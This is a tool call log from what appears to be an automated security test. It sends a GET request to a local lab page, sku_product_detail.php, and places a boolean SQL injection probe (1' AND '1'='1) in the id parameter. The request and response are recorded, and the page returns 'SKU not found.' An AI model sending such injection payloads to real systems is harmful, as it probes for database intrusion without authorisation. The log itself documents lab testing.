# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-7
- **Identifier**: test_sku_product_detail_sqli_b
- **Call ID**: 3EyiZuO0qMhv3aMF8Gb8mo3NpP2

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: id=1%27%20AND%20%271%27%3D%271
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_product_detail.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:8081/sku_product_detail.php)
[info] request packet (236 bytes):
GET /sku_product_detail.php?id=1%2527%2520AND%2520%25271%2527%253D%25271 HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:8081 is open
[info] dns: 160ns, connect: 190.531µs, server: 22.313887ms, total: 22.997594ms
[info] response: HTTP/1.1 200 OK (body size: 198)
[info] request packet [size:236] saved to /home/djx/yakit-projects/temp/http-request-1138786275.txt
[info] response packet [size:396] saved to /home/djx/yakit-projects/temp/http-response-1798335751.txt
[info] response packet (396 bytes):
HTTP/1.1 200 OK
Date: Thu, 11 Jun 2026 05:54:29 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
